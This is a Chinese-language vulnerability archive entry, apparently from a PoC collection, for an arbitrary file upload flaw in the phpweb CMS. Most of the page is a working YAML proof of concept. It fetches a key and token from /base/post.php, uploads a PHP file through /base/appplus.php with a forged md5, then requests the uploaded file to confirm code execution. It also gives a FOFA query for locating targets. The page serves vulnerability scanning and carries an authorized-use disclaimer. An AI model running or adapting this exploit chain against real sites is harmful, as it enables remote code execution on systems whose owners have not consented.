---
title: 'phpweb-appplus-php-upload: phpweb 前台任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: phpweb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpweb-appplus-php-upload.yaml
biupoc_url: https://poc.biu.life/ti/tJ5tgwMFcCJ9wbeDxqSXzu-Qb0xk1YA9TxeY24L6ar2iShKFSXHVvgYHFVQZEHvauoEHxGqYE2DJI1iaAtJ0qCP_UQCl6ZSlAzpXdq8Ja-KD
references:
- https://zone.ci/aliyun/ali_nonvd/259048.html
- https://www.o2oxy.cn/2582.html
- https://blog.csdn.net/weixin_44508748/article/details/105671332
- https://avd.aliyun.com/detail?id=AVD-2023-1678770
- https://github.com/myh0st/scripts/blob/master/poc-yaml-phpweb-appplus-php-upload.py
- https://forum.90sec.com/t/topic/775
---

# phpweb-appplus-php-upload: phpweb 前台任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tJ5tgwMFcCJ9wbeDxqSXzu-Qb0xk1YA9TxeY24L6ar2iShKFSXHVvgYHFVQZEHvauoEHxGqYE2DJI1iaAtJ0qCP_UQCl6ZSlAzpXdq8Ja-KD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpweb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="PHPWEB"

## PoC

```yaml
id: phpweb-appplus-php-upload

info:
  name: phpweb 前台任意文件上传
  author: xpoc
  severity: critical
  verified: true
  description: |-
    fofa: app="PHPWEB"
  reference:
    - https://xz.aliyun.com/t/7053
  tags: phpweb,upload,php
  created: 2023/06/22

set:
  f1: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
  randname: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /base/post.php
      body: act=appcode
    expression: response.status == 200 && response.body.bcontains(b"k=") && response.body.bcontains(b"t=")
    output:
      search: '"k=(?P<key>\\w+)&t=(?P<token>\\d+)".bsubmatch(response.body)'
      key: search["key"]
      token: search["token"]
      md: md5(key + token)
  r1:
    request:
      method: POST
      path: /base/appplus.php
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{{randname}}.php\"\r\nContent-Type: application/octet-stream\r\n\r\n<?php echo md5({{f1}});unlink(__FILE__);?>\r\n------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"act\"\r\n\nupload\r\n------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"r_size\"\r\n\n41\r\n------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"t\"\r\n\n{{token}}\r\n------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"m\"\r\n\n{{md}}\r\n------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"path\"\r\n\nupload\r\n------WebKitFormBoundary{{rboundary}}--\r\n"
    expression: response.status == 200 && response.body.bcontains(b".php")
    output:
      search: '"upload/(?P<fname>\\w+.php)".bsubmatch(response.body)'
      fname: search["fname"]
  r2:
    request:
      method: GET
      path: /upload/{{fname}}
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(f1))))
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_phpweb-appplus-php-upload-phpweb-前台任意文件上传.yaml`](../../pocs/2025/2025_phpweb-appplus-php-upload-phpweb-前台任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpweb-appplus-php-upload.yaml
- https://zone.ci/aliyun/ali_nonvd/259048.html
- https://www.o2oxy.cn/2582.html
- https://blog.csdn.net/weixin_44508748/article/details/105671332
- https://avd.aliyun.com/detail?id=AVD-2023-1678770
- https://github.com/myh0st/scripts/blob/master/poc-yaml-phpweb-appplus-php-upload.py
- https://forum.90sec.com/t/topic/775
